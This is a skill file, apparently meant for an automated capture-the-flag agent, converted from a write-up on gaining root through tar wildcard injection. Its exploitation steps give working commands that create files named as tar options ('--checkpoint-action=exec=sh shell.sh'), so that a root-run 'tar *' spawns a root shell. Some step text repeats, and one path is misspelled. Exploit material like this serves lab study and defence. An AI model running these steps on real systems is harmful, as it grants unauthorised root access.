---
id: challenge-tar-wildcard-injection-privesc-0d817e
name: tar wildcard injection PrivEsc
description: For example, below command can be executed as root.
category: pwn
triggers: [tar wildcard injection privesc, general, unknown, tar, wildcard, injection, privesc]
tools: [file]
artifacts: [.tar]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-b7ddaf12555d
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# tar wildcard injection PrivEsc

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-b7ddaf12555d.json` (`TECH-F9B2F6DD40F7AD99`)
**Source validation:** `imported`

## When to use

- tar wildcard injection PrivEsc
- general
- Unknown

## Steps

### 1. Investigation

For example, below command can be executed as root.

```bash
sudo -l

(root) NOPASSWD: /opt/backup/baskup.sh
```

### 2. Check If the File Contains Tar Command with Wildcards

We need to check the content in the file. The above tar command means that it creates an arvhived file from any input file because it passes wildcard (*).

```bash
cat /opt/backup/backup.sh

# -cf: create an archived file
tar -cf backup.tar *
```

### 3. Exploitation

Now create a payload for privilege escalation. We've created three files. Now execute "tar" command as root with wildcard. After a while, we should see the current user switch to root.

```bash
cd /opt/backup
echo -e '#!/bin/bash\n/bin/bash' > shell.sh
echo "" > "--checkpoint-action=exec=sh shell.sh"
echo "" > --checkpoint=1
```

### 4. Exploitation (command 2)

Now create a payload for privilege escalation. We've created three files. Now execute "tar" command as root with wildcard. After a while, we should see the current user switch to root.

```bash
ls /opt/backup

shell.sh  '--checkpoint-action=exec=sh shell.sh'  '--checkpoint=1'
```

### 5. Exploitation (command 3)

Now create a payload for privilege escalation. We've created three files. Now execute "tar" command as root with wildcard. After a while, we should see the current user switch to root.

```bash
sudo tar -cf example.tar *
```

## Placeholders to review

`NOPASSWD`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
